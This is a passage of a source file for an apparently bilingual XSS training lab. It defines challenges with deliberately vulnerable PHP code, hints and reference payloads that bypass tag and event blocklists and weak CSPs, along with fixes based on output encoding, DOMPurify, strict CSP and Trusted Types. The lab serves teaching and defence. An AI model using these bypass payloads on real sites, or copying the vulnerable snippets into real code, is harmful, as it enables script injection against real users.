      L("Técnicas típicas: mayúsculas mezcladas (<ScRiPt>), anidar la palabra borrada (<scr<script>ipt>), etiquetas menos conocidas (<details>, <svg>), eventos raros (ontoggle, onfocusin) y llamadas sin paréntesis (alert`1`, throw con onerror).", "Typical techniques: mixed case (<ScRiPt>), nesting the removed word (<scr<script>ipt>), lesser-known tags (<details>, <svg>), rare events (ontoggle, onfocusin) and calls without parentheses (alert`1`, throw with onerror)."),
      L("La lista del curso (payload-box) clasifica estos trucos por familias, y la chuleta del laboratorio los agrupa por contexto con búsqueda. Úsalas como inspiración, pero escribe tu propio payload mínimo a partir del contexto.", "The course list (payload-box) groups these tricks by family, and the lab's cheat sheet groups them by context with search. Use them for inspiration, but write your own minimal payload from the context."),
    ],
    res: ["pbox", "owprev", "psctx"],
    ch: [
      { id: "s06-mayus", kind: "reflected", ctx: "html", lvl: 2, wstg: "INPV-01",
        t: L("El filtro que solo borra <script>", "The filter that only removes <script>"),
        brief: L("El campo de cupón borra las etiquetas script antes de pintar tu código.", "The coupon field removes script tags before printing your code."),
        field: { label: L("Parámetro cupon de /carrito", "cupon parameter of /cart"), ph: "VERANO10", where: "param", name: "cupon" },
        code: {
          u: "$c = preg_replace('#</?script[^>]*>#', '', $_GET['cupon']);    // distingue mayúsculas\n?><p>Cupón no válido: <?= $c ?></p>",
          r: "$c = preg_replace('#</?script[^>]*>#i', '', $_GET['cupon']);   // sin mayúsculas, UNA pasada\n?><p>Cupón no válido: <?= $c ?></p>",
        },
        build: (P, k) => page({ path: "/carrito?cupon=" + enc(P), body: `<h1>Carrito</h1><div class="box"><p>Cupón no válido: ${k === "r" ? F.stripScriptCI(P) : F.stripScript(P)}</p></div>` }),
        hints: [
          L("Esta vez la idea es usar <script> igualmente, no cambiar de etiqueta.", "This time the idea is to use <script> anyway, not switch tags."),
          L("Usuario: el patrón busca «script» en minúsculas.", "User: the pattern looks for «script» in lowercase."),
          L("Root: el filtro borra una vez. Mete la etiqueta dentro de sí misma para que, al borrarla, se forme otra.", "Root: the filter removes once. Put the tag inside itself so that removing it forms another."),
        ],
        ref: { u: "<ScRiPt>alert(1)</ScRiPt>", r: "<scr<script>ipt>alert(1)</scr</script>ipt>" },
        why: L("HTML no distingue mayúsculas en las etiquetas, y un reemplazo de una pasada puede reconstruir justo lo que borra.", "HTML tags are case-insensitive, and a single-pass replace can rebuild exactly what it removes."),
        fix: L("No limpies, codifica. Si tienes que aceptar HTML, usa un saneador basado en un analizador real (DOMPurify) en lugar de expresiones regulares.", "Do not clean, encode. If you must accept HTML, use a sanitiser built on a real parser (DOMPurify) instead of regexes."),
      },
      { id: "s06-etiquetas", kind: "reflected", ctx: "html", lvl: 3, wstg: "INPV-01",
        t: L("La lista negra de etiquetas y eventos", "The tag and event blocklist"),
        brief: L("Un «WAF» casero bloquea script, img, svg e iframe; en root también los eventos más conocidos.", "A home-made «WAF» blocks script, img, svg and iframe; at root also the best-known events."),
        field: { label: L("Parámetro asunto de /soporte", "asunto parameter of /support"), ph: "Problema con mi pedido", where: "param", name: "asunto" },
        code: {
          u: "$a = preg_replace('#</?(script|img|svg|iframe)\\b[^>]*>#i', '', $_GET['asunto']);",
          r: "$a = preg_replace('#</?(script|img|svg|iframe)\\b[^>]*>#i', '', $_GET['asunto']);\n$a = preg_replace('/on(load|error|mouseover|focus|click|toggle|blur|input|change|pointerover|mouseenter)\\s*=/i', 'x=', $a);",
        },
        build: (P, k) => {
          let a = F.blockTags(P); if (k === "r") a = F.blockEvents(a);
          return page({ path: "/soporte?asunto=" + enc(P), body: `<h1>Soporte</h1><div class="box"><p>Has abierto: ${a}</p></div>` });
        },
        hints: [
          L("Busca una etiqueta que no esté en la lista y que ejecute algo sola.", "Look for a tag that is not on the list and runs something by itself."),
          L("Usuario: <details open> dispara ontoggle sin que nadie haga nada.", "User: <details open> fires ontoggle without anyone doing anything."),
          L("Root: la lista mira onfocus=, no onfocusin=. La víctima enfoca los campos de la página.", "Root: the list checks onfocus=, not onfocusin=. The victim focuses the page's fields."),
        ],
        ref: { u: "<details open ontoggle=alert(1)>", r: "<input onfocusin=alert(1)>" },
        why: L("HTML tiene más de cien eventos y decenas de etiquetas que los admiten. Una lista negra siempre olvida alguno.", "HTML has over a hundred events and dozens of tags that accept them. A blocklist always forgets one."),
        fix: L("Codificación de salida. Un WAF es una capa más, nunca la defensa principal. Revisa la cobertura de tu filtro con la lista del curso, pero no confíes en ella.", "Output encoding. A WAF is one more layer, never the main defence. Check your filter's coverage with the course list, but do not rely on it."),
      },
      { id: "s06-parentesis", kind: "reflected", ctx: "html", lvl: 3, wstg: "INPV-01",
        t: L("Sin paréntesis", "No parentheses"),
        brief: L("El filtro elimina ( y ). En root, también los backticks.", "The filter strips ( and ). At root, backticks too."),
        field: { label: L("Parámetro nota de /pedido", "nota parameter of /order"), ph: "Dejar en portería", where: "param", name: "nota" },
        code: {
          u: "$n = str_replace(['(', ')'], '', $_GET['nota']);\n?><p>Nota: <?= $n ?></p>",
          r: "$n = str_replace(['(', ')', '`'], '', $_GET['nota']);\n?><p>Nota: <?= $n ?></p>",
        },
        build: (P, k) => page({ path: "/pedido?nota=" + enc(P), body: `<h1>Pedido 4821</h1><div class="box"><p>Nota: ${k === "r" ? F.noParensTicks(P) : F.noParens(P)}</p></div>` }),
        hints: [
          L("Las etiquetas pasan; lo difícil es llamar a una función sin ( ).", "Tags get through; the hard part is calling a function without ( )."),
          L("Usuario: una plantilla etiquetada (alert`1`) es una llamada sin paréntesis.", "User: a tagged template (alert`1`) is a call without parentheses."),
          L("Root: si asignas alert a window.onerror, cualquier error que lances lo llama. throw no necesita paréntesis.", "Root: if you assign alert to window.onerror, any error you throw calls it. throw needs no parentheses."),
        ],
        ref: { u: "<img src=x onerror=alert`1`>", r: "<img src=x onerror=\"window.onerror=alert;throw 1\">" },
        why: L("JavaScript tiene varias formas de invocar funciones: plantillas etiquetadas, manejadores de error, getters, constructores… Quitar caracteres no elimina la ejecución.", "JavaScript has several ways to invoke functions: tagged templates, error handlers, getters, constructors… Removing characters does not remove execution."),
        fix: L("Codifica la salida. Con HTML codificado no hay etiqueta ni atributo donde escribir el JavaScript, tenga o no paréntesis.", "Encode the output. With encoded HTML there is no tag or attribute to write JavaScript in, with or without parentheses."),
      },
      { id: "s06-espacios", kind: "reflected", ctx: "html", lvl: 3, wstg: "INPV-01",
        t: L("Sin espacios", "No spaces"),
        brief: L("El campo de valoración borra todos los espacios. En root, además, quita «/on…=».", "The rating field deletes every space. At root it also removes «/on…=»."),
        field: { label: L("Parámetro comentario de /valoracion", "comentario parameter of /rating"), ph: "Muy buenas", where: "param", name: "comentario" },
        code: {
          u: "$c = preg_replace('/\\s+/', '', $_GET['comentario']);\n?><p>Tu valoración: <?= $c ?></p>",
          r: "$c = preg_replace('/\\s+/', '', $_GET['comentario']);\n$c = preg_replace('#[\\s/]on\\w+\\s*=#i', 'x=', $c);\n?><p>Tu valoración: <?= $c ?></p>",
        },
        build: (P, k) => { let c = F.noSpaces(P); if (k === "r") c = c.replace(/[\s/]on\w+\s*=/gi, "x="); return page({ path: "/valoracion?comentario=" + enc(P), body: `<h1>Valoración</h1><div class="box"><p>Tu valoración: ${c}</p></div>` }); },
        hints: [
          L("Sin espacios no puedes separar atributos con un espacio… pero HTML tiene más separadores.", "Without spaces you cannot separate attributes with a space… but HTML has more separators."),
          L("Usuario: una barra / separa el nombre de la etiqueta del primer atributo.", "User: a slash / separates the tag name from the first attribute."),
          L("Root: «/on…=» también desaparece. Tras un valor entre comillas no hace falta ningún separador.", "Root: «/on…=» disappears too. After a quoted value no separator is needed at all."),
        ],
        ref: { u: "<svg/onload=alert(1)>", r: "<svg/id=\"a\"onload=alert(1)>" },
        why: L("El filtro asume que un atributo necesita un espacio delante. La gramática de HTML admite barras y, tras unas comillas, nada en absoluto.", "The filter assumes an attribute needs a space before it. HTML grammar accepts slashes and, after a quote, nothing at all."),
        fix: L("Codifica la salida en lugar de borrar caracteres: con < y > convertidos en entidades no hay etiqueta, tenga o no espacios.", "Encode the output instead of deleting characters: with < and > turned into entities there is no tag, with or without spaces."),
      },
      { id: "s06-svg", kind: "reflected", ctx: "html", lvl: 3, wstg: "INPV-01",
        t: L("La lista negra que olvidó SVG", "The blocklist that forgot SVG"),
        brief: L("El perfil de equipo bloquea quince etiquetas «peligrosas». En root, además, los eventos más conocidos.", "The team profile blocks fifteen «dangerous» tags. At root it also blocks the best-known events."),
        field: { label: L("Parámetro descripcion de /equipo", "descripcion parameter of /team"), ph: "Soporte técnico", where: "param", name: "descripcion" },
        code: {
          u: "$d = preg_replace('#</?(script|img|iframe|body|details|input|video|audio|object|style|link|a|button|select|textarea|marquee)\\b[^>]*>#i', '', $_GET['descripcion']);",
          r: "// además:\n$d = preg_replace('/on(load|error|focus|toggle|mouseover|click|pointerover|mouseenter|focusin|loadstart)\\s*=/i', 'x=', $d);",
        },
        build: (P, k) => { let d = P.replace(/<\/?(script|img|iframe|body|details|input|video|audio|object|style|link|a|button|select|textarea|marquee)\b[^>]*>/gi, ""); if (k === "r") d = d.replace(/on(load|error|focus|toggle|mouseover|click|pointerover|mouseenter|focusin|loadstart)\s*=/gi, "x="); return page({ path: "/equipo?descripcion=" + enc(P), body: `<h1>Equipo</h1><div class="box"><p>${d}</p></div>` }); },
        hints: [
          L("Repasa la lista: no aparece svg ni math. SVG es un lenguaje con sus propios eventos.", "Review the list: neither svg nor math appears. SVG is a language with its own events."),
          L("Usuario: <svg> acepta onload, y se dispara al crearse.", "User: <svg> accepts onload, and it fires when created."),
          L("Root: onload está vetado. Las animaciones SMIL tienen eventos propios: onbegin salta al arrancar la animación.", "Root: onload is banned. SMIL animations have their own events: onbegin fires when the animation starts."),
        ],
        ref: { u: "<svg onload=alert(1)>", r: "<svg><animate onbegin=alert(1) attributeName=x dur=1s>" },
        why: L("SVG y MathML traen etiquetas y eventos que casi ninguna lista negra conoce: onbegin, onend, onrepeat… Cada lenguaje embebido en HTML amplía la superficie.", "SVG and MathML bring tags and events almost no blocklist knows: onbegin, onend, onrepeat… Every language embedded in HTML widens the surface."),
        fix: L("Una lista blanca de etiquetas con un saneador real (DOMPurify), no una lista negra. Y, por encima, codificar la salida cuando no se necesite HTML.", "An allowlist of tags with a real sanitiser (DOMPurify), not a blocklist. And above all, encode the output when no HTML is needed."),
      },
    ]},

  /* ---------------- S07 ---------------- */
  { id: "s07", icon: "shield", mins: 45, wstg: ["CONF-12", "CLNT-02"],
    title: L("Content Security Policy (CSP)", "Content Security Policy (CSP)"),
    goal: L("Leer una CSP, ver por qué una mal puesta no frena nada y entender los gadgets de scripts.", "Read a CSP, see why a poor one stops nothing and understand script gadgets."),
    theory: [
      L("La CSP es una cabecera que dice al navegador de dónde puede cargar y ejecutar scripts. No arregla el XSS: limita lo que el payload consigue ejecutar. Es la segunda capa, después de codificar.", "CSP is a header that tells the browser where scripts may be loaded and run from. It does not fix XSS: it limits what the payload can execute. It is the second layer, after encoding."),
      L("Lo que la anula: 'unsafe-inline' (permite <script> y eventos en línea), data: o comodines en script-src, y nonces que no cambian en cada respuesta.", "What defeats it: 'unsafe-inline' (allows inline <script> and events), data: or wildcards in script-src, and nonces that do not change per response."),
      L("Una CSP estricta usa nonce aleatorio por respuesta (o hashes) y 'strict-dynamic', más object-src 'none' y base-uri 'none'. Aun así, si un script de confianza lee del DOM y crea scripts, tu HTML inyectado puede guiarlo: es un «gadget».", "A strict CSP uses a per-response random nonce (or hashes) and 'strict-dynamic', plus object-src 'none' and base-uri 'none'. Even so, if a trusted script reads from the DOM and creates scripts, your injected HTML can steer it: a «gadget»."),
      L("En auditoría (WSTG-CONF-12) revisa la cabecera con CSP Evaluator y documenta cada directiva débil.", "In an audit (WSTG-CONF-12) review the header with CSP Evaluator and document each weak directive."),
    ],
    res: ["pscsp", "owcsp", "strict", "cspeval", "mdncsp"],
    ch: [
      { id: "s07-nonce", kind: "reflected", ctx: "html", lvl: 2, wstg: "CONF-12",
        t: L("Una CSP de adorno y un nonce fijo", "A decorative CSP and a fixed nonce"),
        brief: L("Las reseñas se pintan sin codificar, pero la web presume de CSP.", "Reviews are printed unencoded, but the site boasts a CSP."),
        field: { label: L("Parámetro resena de /producto", "resena parameter of /product"), ph: "Muy cómodas", where: "param", name: "resena" },
        code: {
          u: "Content-Security-Policy: script-src 'self' 'unsafe-inline'\n\n<h2>Reseña: <?= $_GET['resena'] ?></h2>",
          r: "Content-Security-Policy: script-src 'nonce-aurora2024'\n\n<h2>Reseña: <?= $_GET['resena'] ?></h2>\n<script nonce=\"aurora2024\">cargarEstrellas()</script>   <!-- el nonce no cambia nunca -->",
        },
        build: (P, k) => page({ path: "/producto?resena=" + enc(P), csp: k === "r" ? "script-src 'nonce-aurora2024'" : "script-src 'self' 'unsafe-inline'", body: `<h1>Zapatilla Nimbo</h1><div class="box"><h2>Reseña: ${P}</h2><p id="est" class="muted">★★★★☆</p></div><script nonce="aurora2024">document.getElementById('est').title = '4 de 5';<\/script>` }),
        hints: [
          L("Lee la cabecera antes de lanzar nada: ¿qué permite script-src?", "Read the header before firing anything: what does script-src allow?"),
          L("Usuario: 'unsafe-inline' permite cualquier script o evento en línea. Tu payload de siempre funciona.", "User: 'unsafe-inline' allows any inline script or event. Your usual payload works."),
          L("Root: solo valen los scripts con el nonce correcto… y el nonce está en el código fuente, siempre igual.", "Root: only scripts with the right nonce run… and the nonce is in the page source, always the same."),
        ],
        ref: { u: "<img src=x onerror=alert(1)>", r: "<script nonce=aurora2024>alert(1)</script>" },
        why: L("'unsafe-inline' desactiva la protección contra XSS de la CSP. Y un nonce solo vale si el atacante no puede predecirlo: tiene que ser aleatorio en cada respuesta.", "'unsafe-inline' disables CSP's XSS protection. And a nonce only works if the attacker cannot predict it: it must be random on every response."),
        fix: L("Genera el nonce con un generador criptográfico en cada respuesta (base64 de 128 bits), quita 'unsafe-inline' y añade object-src 'none'; base-uri 'none'. Y, sobre todo, codifica la reseña.", "Generate the nonce with a cryptographic RNG on every response (base64 of 128 bits), drop 'unsafe-inline' and add object-src 'none'; base-uri 'none'. Above all, encode the review."),
      },
      { id: "s07-gadget", kind: "reflected", ctx: "html", lvl: 3, wstg: "CONF-12",
        t: L("data: en script-src y el gadget de strict-dynamic", "data: in script-src and the strict-dynamic gadget"),
        brief: L("Ahora el nonce es aleatorio en cada carga. Busca lo que la política todavía deja pasar.", "Now the nonce is random on every load. Find what the policy still lets through."),
        field: { label: L("Parámetro comentario de /blog", "comentario parameter of /blog"), ph: "Buen artículo", where: "param", name: "comentario" },
        code: {
          u: "Content-Security-Policy: script-src 'nonce-{aleatorio}' data:\n\n<p>Comentario: <?= $_GET['comentario'] ?></p>",
          r: "Content-Security-Policy: script-src 'nonce-{aleatorio}' 'strict-dynamic'\n\n<p>Comentario: <?= $_GET['comentario'] ?></p>\n<div id=\"widget\" data-src=\"/static/widget.js\"></div>\n<script nonce=\"{aleatorio}\">\n  var w = document.getElementById('widget');\n  var s = document.createElement('script');\n  s.src = w.dataset.src;           // carga lo que diga el primer #widget\n  document.body.appendChild(s);\n</script>",
        },
        build: (P, k) => {
          const n = Math.random().toString(36).slice(2, 12);
          const loader = k === "r" ? `<div id="widget" data-src="/static/widget.js"></div><script nonce="${n}">var w = document.getElementById('widget'); var s = document.createElement('script'); s.src = w.dataset.src; document.body.appendChild(s);<\/script>` : "";
          return page({ site: "Blog de Aurora", path: "/blog?comentario=" + enc(P), csp: k === "r" ? `script-src 'nonce-${n}' 'strict-dynamic'` : `script-src 'nonce-${n}' data:`, body: `<h1>Cómo elegir zapatillas</h1><div class="box"><p>Comentario: ${P}</p></div>${loader}` });
        },
        hints: [
          L("Ya no puedes adivinar el nonce. Mira qué más aparece en script-src.", "You cannot guess the nonce any more. See what else appears in script-src."),
          L("Usuario: data: permite cargar un script cuyo código va en la propia URL: <script src=\"data:text/javascript,…\">.", "User: data: allows loading a script whose code is in the URL itself: <script src=\"data:text/javascript,…\">."),
          L("Root: con 'strict-dynamic', lo que crea un script de confianza también es de confianza. Tu inyección va antes que el #widget legítimo y getElementById devuelve el primero.", "Root: with 'strict-dynamic', whatever a trusted script creates is trusted too. Your injection comes before the real #widget and getElementById returns the first one."),
        ],
        ref: { u: "<script src=\"data:text/javascript,alert(1)\"></script>", r: "<div id=\"widget\" data-src=\"data:text/javascript,alert(1)\"></div>" },
        why: L("data: en script-src equivale a permitir scripts en línea. Y 'strict-dynamic' confía en lo que carguen los scripts con nonce: si leen del DOM, tu HTML decide qué cargan (un gadget). No necesitas ni una etiqueta <script>.", "data: in script-src amounts to allowing inline scripts. And 'strict-dynamic' trusts whatever nonced scripts load: if they read from the DOM, your HTML decides what they load (a gadget). You do not even need a <script> tag."),
        fix: L("Quita data: y comodines de script-src. En el cargador, no leas la URL del DOM: usa una lista fija de scripts permitidos. Y codifica el comentario, que es el fallo de base.", "Remove data: and wildcards from script-src. In the loader, do not read the URL from the DOM: use a fixed list of allowed scripts. And encode the comment, the root bug."),
      },
    ]},

  /* ---------------- S08 ---------------- */
  { id: "s08", icon: "shield-check", mins: 50, wstg: ["INPV-01", "CLNT-01", "CONF-12", "SESS-02"],
    title: L("Defensas: codificar, CSP y Trusted Types", "Defences: encoding, CSP and Trusted Types"),
    goal: L("Cambiar de lado: escribe tú la defensa y comprueba que los ataques ya no se ejecutan.", "Switch sides: write the defence yourself and check that the attacks no longer run."),
    theory: [
      L("1. Codificación de salida según el contexto: entidades HTML en el cuerpo y en atributos con comillas; JSON con < escapado dentro de scripts; encodeURIComponent en parámetros de URL y lista blanca de esquemas en href y src. Es la defensa principal.", "1. Context-aware output encoding: HTML entities in the body and quoted attributes; JSON with < escaped inside scripts; encodeURIComponent for URL parameters and a scheme allowlist for href and src. It is the main defence."),
      L("2. Saneado cuando debes aceptar HTML (editores, Markdown): DOMPurify o un saneador equivalente basado en un analizador real, nunca expresiones regulares.", "2. Sanitising when you must accept HTML (editors, Markdown): DOMPurify or an equivalent sanitiser built on a real parser, never regexes."),
      L("3. APIs seguras en el DOM: textContent, setAttribute con valores validados, nada de eval. Trusted Types obliga a que todo lo que llega a innerHTML pase por una política revisada.", "3. Safe DOM APIs: textContent, setAttribute with validated values, no eval. Trusted Types forces everything that reaches innerHTML through a reviewed policy."),
      L("4. Capas que reducen el impacto: CSP estricta con nonce, cookies HttpOnly (el script no puede leerlas, aunque el XSS sigue pudiendo actuar como la víctima), SameSite y plantillas con escape automático. Cuidado con las salidas de emergencia: dangerouslySetInnerHTML, v-html, |safe.", "4. Layers that reduce impact: strict nonce CSP, HttpOnly cookies (scripts cannot read them, although XSS can still act as the victim), SameSite and auto-escaping templates. Beware the escape hatches: dangerouslySetInnerHTML, v-html, |safe."),
    ],
    res: ["owprev", "owdom", "psprev", "purify", "mdntt", "mdnck", "strict"],
    ch: [
      { id: "s08-codifica", kind: "defense", ctx: "html", lvl: 2, wstg: "INPV-01",
        t: L("Escribe la función de codificación", "Write the encoding function"),
        brief: L("Escribe el cuerpo de codifica(s). La página la usa para pintar varios textos de prueba, algunos con ataques. Ganas si todos se ven como texto exacto y nada se ejecuta.", "Write the body of codifica(s). The page uses it to print several test strings, some with attacks. You win if all show as exact text and nothing runs."),
        goal: {
          u: L("Usuario: protege el cuerpo HTML (<p>…</p>).", "User: protect the HTML body (<p>…</p>)."),
          r: L("Root: protege también un atributo con comillas simples (value='…').", "Root: also protect a single-quoted attribute (value='…')."),
        },
        field: { label: L("Cuerpo de function codifica(s) { … }", "Body of function codifica(s) { … }"), ph: "return s;", where: "code", name: "codifica" },
        code: {
          u: "function codifica(s) { /* tu código */ }\nfor (const a of PRUEBAS) html += '<p>' + codifica(a) + '</p>';",
          r: "function codifica(s) { /* tu código */ }\nfor (const a of PRUEBAS) html += '<p>' + codifica(a) + '</p>'\n                     + \"<input value='\" + codifica(a) + \"'>\";",
        },
        build: (P, k) => {
          const A = ["<script>alert(1)</script>", "<img src=x onerror=alert(2)>", "Tom & Jerry <3", "&lt;b&gt; es texto"];
          if (k === "r") A.push("' onfocus=alert(3) autofocus x='", "O'Brien \"el rápido\"");
          const js = JSON.stringify(A).replace(/</g, "\\u003c");
          const R = k === "r" ? "true" : "false";
          return page({ site: "Aurora · pruebas", path: "/qa/codificacion", body: `<h1>Banco de pruebas</h1><div class="box" id="o"></div><script>function codifica(s) {\n${P.replace(/<\/script/gi, "<\\/script")}\n}<\/script><script>var A = ${js}, R = ${R}; (function () { var h = ''; for (var i = 0; i < A.length; i++) { h += '<p id="p' + i + '">' + codifica(A[i]) + '</p>'; if (R) h += "<input id='i" + i + "' value='" + codifica(A[i]) + "'>"; } document.write(h); })();<\/script><script>setTimeout(function () { var ok = false; try { ok = A.every(function (a, i) { var p = document.getElementById('p' + i), f = document.getElementById('i' + i); return p && p.textContent === a && (!R || (f && f.value === a)); }); } catch (e) {} if (ok) __lab.ok('codifica'); }, 400);<\/script>` });
        },
        win: (h) => Hx.legit(h) && !Hx.exec(h),
        hints: [
          L("Convierte cada carácter especial en su entidad HTML. ¿Cuáles cambian el significado en el cuerpo?", "Turn each special character into its HTML entity. Which ones change the meaning in the body?"),
          L("Usuario: & < y >, y & el primero (si no, rompes tus propias entidades).", "User: & < and >, with & first (otherwise you break your own entities)."),
          L("Root: en un atributo también cuentan \" y '. Una sola expresión regular con una tabla de entidades es lo más limpio.", "Root: in an attribute \" and ' count too. A single regex with an entity table is cleanest."),
        ],
        ref: {
          u: "return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');",
          r: "return String(s).replace(/[&<>\"']/g, function (c) { return '&#' + c.charCodeAt(0) + ';'; });",
        },
        why: L("El contexto decide qué caracteres son peligrosos: en el cuerpo bastan & < >, pero en un atributo la comilla que lo delimita termina el valor.", "The context decides which characters are dangerous: in the body & < > are enough, but in an attribute the delimiting quote ends the value."),
        fix: L("En producción no escribas tu propia función: usa la de tu plataforma (htmlspecialchars con ENT_QUOTES, escape automático de la plantilla, textContent en el DOM) y deja este ejercicio como forma de entender qué hace.", "In production do not write your own function: use your platform's (htmlspecialchars with ENT_QUOTES, template auto-escaping, textContent in the DOM) and keep this exercise as a way to understand what it does."),
      },
      { id: "s08-csp", kind: "defense", ctx: "html", lvl: 3, wstg: "CONF-12",
        t: L("Escribe una CSP que frene el XSS", "Write a CSP that stops the XSS"),
        brief: L("La página tiene un XSS sin arreglar. Escribe la política (Content-Security-Policy) que bloquee los ataques sin romper el script legítimo, que lleva nonce=\"n0nc3lab\".", "The page has an unfixed XSS. Write the policy (Content-Security-Policy) that blocks the attacks without breaking the legitimate script, which carries nonce=\"n0nc3lab\"."),
        goal: {
          u: L("Usuario: bloquea el <script> y el evento inyectados; el script con nonce debe seguir funcionando.", "User: block the injected <script> and event; the nonced script must keep working."),
          r: L("Root: bloquea también data: y javascript:, y añade object-src 'none' y base-uri 'none'.", "Root: also block data: and javascript:, and add object-src 'none' and base-uri 'none'."),
        },
        field: { label: L("Valor de Content-Security-Policy", "Content-Security-Policy value"), ph: "script-src …", where: "csp", name: "csp" },
        code: {
          u: "<!-- XSS ya presente en la página -->\n<img src=x onerror=alert(1)>\n<script>alert(2)</script>\n<!-- script legítimo -->\n<script nonce=\"n0nc3lab\">iniciarTienda()</script>",
          r: "<!-- además -->\n<script src=\"data:text/javascript,alert(3)\"></script>\n<a href=\"javascript:alert(4)\">¡Premio!</a>",
        },
        build: (P, k) => {
          const extra = k === "r" ? `<script src="data:text/javascript,alert(3)"><\/script><p><a href="javascript:alert(4)">¡Premio!</a></p>` : "";
          return page({ site: "Aurora · CSP", path: "/qa/csp", csp: P.trim() || "-", body: `<h1>Tienda</h1><div class="box"><p id="estado">Cargando…</p><img src=x onerror=alert(1)><script>alert(2)<\/script>${extra}</div><script nonce="n0nc3lab">document.getElementById('estado').textContent = 'Tienda lista'; __lab.ok('legit');<\/script>` });
        },
        win: (h, P, k) => Hx.legit(h) && !Hx.exec(h) && (k === "u" || (/object-src\s+'none'/i.test(P) && /base-uri\s+'none'/i.test(P))),
        hints: [
          L("La directiva clave es script-src. Si no pones 'unsafe-inline', los eventos y scripts en línea quedan fuera.", "The key directive is script-src. Without 'unsafe-inline', inline events and scripts are out."),
          L("Usuario: permite solo el nonce del script legítimo: script-src 'nonce-…'.", "User: allow only the legitimate script's nonce: script-src 'nonce-…'."),
          L("Root: sin data: en script-src ya cae el tercer ataque; separa directivas con ; y añade las dos que faltan.", "Root: without data: in script-src the third attack is already blocked; separate directives with ; and add the two missing ones."),
        ],
        ref: { u: "script-src 'nonce-n0nc3lab'", r: "script-src 'nonce-n0nc3lab'; object-src 'none'; base-uri 'none'" },
        why: L("Con un nonce y sin 'unsafe-inline', el navegador solo ejecuta los scripts marcados: los eventos en línea, javascript: y los scripts sin nonce se bloquean aunque el XSS siga ahí.", "With a nonce and no 'unsafe-inline', the browser only runs marked scripts: inline events, javascript: and scripts without a nonce are blocked even though the XSS is still there."),
        fix: L("En producción: nonce aleatorio por respuesta, 'strict-dynamic' para los scripts que cargan otros, object-src 'none', base-uri 'none' y report-to para ver violaciones. Revisa el resultado en CSP Evaluator. Y arregla el XSS: la CSP es la red, no la cura.", "In production: per-response random nonce, 'strict-dynamic' for scripts that load others, object-src 'none', base-uri 'none' and report-to to see violations. Check the result in CSP Evaluator. And fix the XSS: CSP is the net, not the cure."),
      },
      { id: "s08-tt", kind: "defense", ctx: "dom", lvl: 3, wstg: "CLNT-01",
        t: L("Cierra el sumidero: textContent y Trusted Types", "Close the sink: textContent and Trusted Types"),
        brief: L("El código hace salida.innerHTML = nombre, y nombre trae un ataque. Escribe el código que pinta nombre sin ejecutar nada; debe verse el texto exacto.", "The code does salida.innerHTML = nombre, and nombre carries an attack. Write the code that shows nombre without running anything; the exact text must appear."),
        goal: {
          u: L("Usuario: pinta nombre de forma segura (variables: salida, nombre).", "User: show nombre safely (variables: salida, nombre)."),
          r: L("Root: la página activa Trusted Types y el equipo quiere seguir usando innerHTML. Crea una política llamada lab que codifique y úsala.", "Root: the page enables Trusted Types and the team wants to keep using innerHTML. Create a policy named lab that encodes, and use it."),
        },
        field: { label: L("Tu código (sustituye a salida.innerHTML = nombre)", "Your code (replaces salida.innerHTML = nombre)"), ph: "salida.innerHTML = nombre;", where: "code", name: "dom" },
        code: {
          u: "var salida = document.getElementById('salida');\nvar nombre = '<img src=x onerror=alert(1)>Ana';\nsalida.innerHTML = nombre;   // ← sustitúyelo",
          r: "Content-Security-Policy: require-trusted-types-for 'script'; trusted-types lab\n\nvar salida = document.getElementById('salida');\nvar nombre = '<img src=x onerror=alert(1)>Ana';\nsalida.innerHTML = nombre;   // ← ahora lanza TypeError",
        },
        build: (P, k) => {
          const nombre = "<img src=x onerror=alert(1)>Ana & <b>co</b>";
          return page({ site: "Aurora · DOM", path: "/qa/dom", csp: k === "r" ? "require-trusted-types-for 'script'; trusted-types lab" : "", body: `<h1>Hola</h1><div class="box"><p id="salida"></p></div><script>var salida = document.getElementById('salida'), nombre = ${JSON.stringify(nombre).replace(/</g, "\\u003c")};\ntry {\n${P.replace(/<\/script/gi, "<\\/script")}\n} catch (e) { setTimeout(function () { throw e; }); }<\/script><script>setTimeout(function () { if (salida.textContent === nombre) __lab.ok('dom'); }, 400);<\/script>` });
        },
        win: (h, P, k) => Hx.legit(h) && !Hx.exec(h) && (k === "u" || (/createPolicy\s*\(\s*['"]lab['"]/.test(P) && /innerHTML/.test(P))),
        hints: [
          L("Para texto no necesitas un analizador de HTML.", "For text you do not need an HTML parser."),
          L("Usuario: textContent escribe texto, nunca etiquetas.", "User: textContent writes text, never tags."),
          L("Root: trustedTypes.createPolicy('lab', { createHTML: s => … }) devuelve una política; salida.innerHTML = politica.createHTML(nombre).", "Root: trustedTypes.createPolicy('lab', { createHTML: s => … }) returns a policy; salida.innerHTML = policy.createHTML(nombre)."),
        ],
        ref: {
          u: "salida.textContent = nombre;",
          r: "var p = trustedTypes.createPolicy('lab', { createHTML: function (s) { return s.replace(/&/g, '&amp;').replace(/</g, '&lt;'); } });\nsalida.innerHTML = p.createHTML(nombre);",
        },
        why: L("textContent nunca interpreta HTML. Con Trusted Types, el navegador rechaza cualquier cadena en innerHTML que no venga de una política: los sumideros quedan concentrados en unas pocas líneas revisables.", "textContent never parses HTML. With Trusted Types, the browser rejects any string in innerHTML that does not come from a policy: sinks are concentrated in a few reviewable lines."),
        fix: L("Prefiere textContent. Si necesitas HTML, que la política llame a DOMPurify.sanitize. Despliega Trusted Types primero en modo informe (Content-Security-Policy-Report-Only) para encontrar los sumideros.", "Prefer textContent. If you need HTML, have the policy call DOMPurify.sanitize. Roll out Trusted Types in report mode first (Content-Security-Policy-Report-Only) to find the sinks."),
      },
    ]},

  /* ---------------- S09 ---------------- */
  { id: "s09", icon: "trophy", mins: 45, wstg: ["INPV-02", "INPV-01"],
    title: L("Nivel examen", "Exam level"),
    goal: L("Encadenar lo aprendido sin ver la ejecución directamente: XSS ciego y Markdown.", "Chain what you learned without seeing execution directly: blind XSS and Markdown."),
    theory: [
      L("En el examen no te dirán el contexto: mándalo con un canario (una cadena única como xss7q), búscalo en la respuesta y decide el payload por el sitio donde aparece.", "In the exam nobody tells you the context: send a canary (a unique string like xss7q), find it in the response and pick the payload by where it shows up."),
      L("XSS ciego: tu entrada se muestra en un panel que no ves (soporte, logs, administración). En una auditoría real se usa un payload que avisa a un servidor tuyo autorizado; aquí la caja de arena te avisa sola cuando el administrador lo abre.", "Blind XSS: your input is shown in a panel you cannot see (support, logs, admin). In a real audit you use a payload that notifies an authorised server of yours; here the sandbox tells you when the admin opens it."),
